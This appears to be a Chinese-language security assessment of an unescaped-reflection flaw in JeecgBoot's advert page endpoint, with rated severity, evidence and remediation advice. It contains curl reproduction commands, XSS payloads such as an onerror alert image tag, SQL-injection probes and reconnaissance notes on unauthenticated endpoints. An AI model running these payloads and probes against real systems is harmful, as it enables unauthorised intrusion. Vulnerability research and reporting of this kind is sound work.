# JeecgBoot `/advert/index/page` vm 参数未转义反射（Spring 类型转换异常 message → 同源 jQuery `.html()` sink）

## 0. 结论与证据边界（两轮实测）

`GET /jeecgboot/advert/index/page` 的 `vm` 形参是 `java.lang.Boolean`。任何非法字符串都会触发
Spring MVC 参数绑定异常，并把**原始字符串未经 HTML 实体编码**拼进 JSON 响应的 `message`：

- 200 / `Content-Type: application/json` / Content-Length ≈ 123B（基线）→ ≈ 260B（带 payload）
- `<` `>` `'` 逐字保留；仅 `"`→`\"`、`\`→`\\`（Jackson 层 JSON 必需转义），无 `&lt;` / `&#x3c;`
- 已用真实可执行 payload `<img src=x onerror=alert(1)>` 验证逐字回显（不止文本标记）

同源广告落地页对该 `message` 走 `$("#html").html(result.message)`（jQuery）。
即「未转义反射」与「HTML sink」在同一源内同时存在 → 构成输出编码缺口。

**但端到端 DOM output encoding validation 未成立，据实维持 low**，两条硬边界：

1. **编码层锁死**：该 handler 经内容协商只产出 `application/json`。带 `Accept: text/html`、
   `text/plain`、`application/javascript`、`application/xhtml+xml` 一律 **406**
   （Whitelabel Error Page，277B）。直接打开漏洞 URL 不会执行脚本。
2. **无可控调用方**：落地页第 17 行写死 `let vm = detectVM();`（本地布尔返回值），
   `data:{... ,vm:vm}`。穷举同 IP 全部 4 个网页 vhost + 2 个不可达对照组，全页 grep
   `location.search` / `URLSearchParams` 均无命中 —— 没有把 URL 参数喂给 `vm` 的路径。
   且 `vm` 是 Boolean 形参，服务端唯一语义就是布尔值，不接受有意义的字符串输入。

**升级条件（写死判据）**：一旦发现任何「URL 参数 → vm → 同源页面渲染 message」的调用方，
或 advert 模块新增页面把参数透传给该接口，立即升级为 reflected / DOM output encoding validation
（可劫持广告流量、伪造页面内容）。

## 1. 前置条件

- JeecgBoot 3.x（实测 3.9.3）
- 真实 API 前缀从 `/_app.config.js` 的 `VITE_GLOB_API_URL` 取；本例 `/jeecgboot`
  （猜 `/jeecg-boot` 会命中 SPA 兜底 HTML，形成假阴性）
- 目标 80/443 可达，nginx 不校验 Host（裸 IP 即可）
- 零 Cookie / 零 token：`/advert/index/*` 在 Shiro anon 名单
- **必须带齐 6 个 query 参数**：`ua/platform/host/url/referrer/vm`
- `curl -sk --noproxy '*'` 直连（走平台 mitm 代理会被改写 → 假阴性）；串行 ≥1.5s

## 2. 复现

### 2.1 基线（合法布尔值，无可控回显）

```bash
BASE='http://<ip>'; P='/jeecgboot'
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}]\n' \
  "$BASE$P/advert/index/page?ua=m&platform=Linux&host=<any>&url=http%3A%2F%2Fx%2F&referrer=&vm=false"
# 200 / 123B
# {"code":500,"message":"该域名尚未在本广告平台启用！","result":null,"success":false,"timestamp":...}
```

### 2.2 未转义反射（可执行 payload 逐字回显）

```bash
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}]\n' \
  "$BASE$P/advert/index/page?ua=m&platform=Linux&host=<any>&url=http%3A%2F%2Fx%2F&referrer=&vm=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E"
# 200 / Content-Type: application/json / 260B
# {"code":500,"message":"操作失败，Method parameter 'vm': Failed to convert value of type
#  'java.lang.String' to required type 'java.lang.Boolean'; Invalid boolean value
#  [<img src=x onerror=alert(1)>]", ...}
```

`<svg/onload=alert(1)>` 同样原样回显（127B 增量一致）。

### 2.3 字节级转义判读（证明无实体化）

```
vm=<img src=x onerror=alert(1)>";alert(2)//\
→ message 内：[<img src=x onerror=alert(1)>";alert(2)//\\]
```

仅 `"`→`\"`、`\`→`\\`（JSON 必需转义）；`<` `>` `'` 全部原样 ⇒ **无任何 HTML 实体编码**。

### 2.4 内容协商限制（定级 low 的关键一发）

```bash
curl -sS --noproxy '*' -H 'Accept: text/html' -w '\n[%{http_code} %{size_download}]\n' \
  "$BASE$P/advert/index/page?ua=m&platform=L&host=x&url=x&referrer=&vm=false"
# HTTP/1.1 406, Content-Type: text/html;charset=UTF-8, 277B
# <html><body><h1>Whitelabel Error Page</h1>...type=Not Acceptable, status=406...</body></html>
```

`Accept: text/plain` / `application/javascript` / `application/xhtml+xml` 同为 406；
仅 `*/*` 或无 Accept 时回 `application/json`。**该端点无法被诱导成 text/html。**

## 3. sink 与调用方取证

```bash
curl -sS --noproxy '*' "$BASE/" -o landing.html        # 约 3460B（同 IP 多个 vhost 同一份）
grep -n 'html(result.message)' landing.html
# → $("#html").html(result.message)      ← sink
grep -n 'let vm' landing.html
# → let vm = detectVM();                 ← 调用方是本地布尔值，非 URL 参数
grep -nE 'location\.search|URLSearchParams' landing.html
# → 无命中（6 个 vhost 落地页含 20085B 管理后台首页均已查）
```

结论：sink 真实存在，但缺少「验证者可控输入 → vm」的桥；这是本条不能升级的全部原因。

## 4. 判据表

| 观测 | 结论 |
|---|---|
| 200 / 约 260B，`<` `>` `"` 逐字进 message | 未转义反射成立 |
| message 里 payload 已实体化（`&lt;` / `&#x3c;`） | 已修，本条不成立 |
| `Accept: text/html` → 200 + text/html | 直接打开即可执行，应升级定级 |
| `Accept: text/html` → 406 | 只产出 JSON，按 low 处理 |
| 落地页有 `.html(result.message)` 但 `vm` 来自 `detectVM()` | sink+反射共存，端到端不成立 |
| 落地页把 URL 参数写入 vm（`location.search` / `URLSearchParams`） | **立即升级** reflected/DOM output encoding validation |
| 404 / text/html 数百字节 | 前缀错，命中 SPA 兜底 |
| 401 / 93B「token为空!」 | 该叶有鉴权，换入口 |
| 200 但体积远大于 260B | 命中别的分支，核对 Content-Type |

## 5. 常见失败原因

1. API 前缀猜错（JeecgBoot 常见 `/jeecgboot`，不是 `/jeecg-boot`）→ 拿到 SPA HTML。
2. 走代理导致响应被边缘改写，标记消失或体积变化。
3. 只带 `vm` 不带其余 5 个参数 → 走不到该分支（这条最坑，容易误判阳性）。
4. 用 POST 而非 GET → 405 / 空。
5. 用 `-H 'Accept: text/html'` 判成「不可利用」后忘了回头补 `*/*` 的 JSON 分支。

## 6. 升级路径与修复建议

升级路径：找到任何把 URL 参数透传进 `vm` 的前端页面 / 新端点 → 投可执行 payload → headless
（Playwright/Chrome）确认 `alert` 或 DOM 变更落地，再改定级并补端到端证据。

修复：
1. 参数绑定异常只回固定文案，不回显原始值（丢弃 `Invalid boolean value [<value>]` 里的 value）；
   如需回显统一走 `HtmlUtils.htmlEscape`。
2. 前端 `$("#html").html(result.message)` 改 `.text(result.message)`，仅服务端可信模板用 `.html()`。
3. 对 `vm` 做显式白名单（只接受 `true/false`），非法值返回 400 + 固定文案。
4. 补 `X-Content-Type-Options: nosniff`；收敛 advert 模块在 Shiro anon 名单中的暴露范围。

## 7. 同轮阴性排查（省时间，别重复走）

- `/advert/index/{platform}/feedback`：pc/mobile/wx/android 均 200/80B 空壳，非渲染点。
- `/advert/index/addMessage`：恒「参数不完整」(96B)，form-urlencoded 直接拒。
- `/advert/index/getDomianById?id=1..15`：全 `result:null`。
- 注入（阴性）：`apiCallBack?state=abc'` 与 `handCallBack1?callBackId=1 UNION SELECT 1` 响应
  逐字节不变（表名由参数拼成 `ad_log_` / `ad_callback_1`，值走 `id = ?` 预编译）；
  `domainId` 含空格/UNION 被「非法参数」(93B) 拦；`host` 加 `'`/`' OR '1'='1`、`url` 传
  `javascript:alert(1)` / `%%%` 均与基线同档（123B）⇒ 未发现注入。
- 非预期写/执行面（阴性，401/93B「token为空!」）：`/sys/common/upload`、`/sys/oss/file/upload`、
  `/sys/api/dictTableWhiteListCheckBySql`、`/sys/api/getTemplateContent`、`/advert/log/createTable`、
  `/advert/callback/createTable`、`/advert/{domain,custom,rule,message,template}/list`；
  `/jmreport/*` 全 404（报表模块未装）。
- `/advert/index/apiCallBack`、`handCallBack1` 回吐 MyBatis 异常（schema=advert、jar 路径）→
  属另一类 info-leak，见独立条目，不要在本条重复挖。
- 广告物料 OSS 桶：匿名 GET `main.js` 200（非敏感），`PUT` 探针 → 403 AccessDenied「bucket acl」、
  回读 404 ⇒ 桶不可写、不可列举。
- 旁路事实（**未构成可验证链**，仅登记）：CORS 反射任意 Origin 且带
  `Access-Control-Allow-Credentials: true`（OPTIONS 预检回 GET,POST,OPTIONS,PUT,DELETE 与
  `x-access-token`）；但会话以 `x-access-token` 头载（非 Cookie），跨站脚本读不到该 token。

## 8. 检索词

JeecgBoot、3.9.3、advert、index、page、vm、未转义反射、output encoding、jQuery、
`.html()`、DOM sink、Spring、MethodArgumentTypeMismatchException、Method parameter、
406 Not Acceptable、Whitelabel Error Page、detectVM、Jackson 转义、low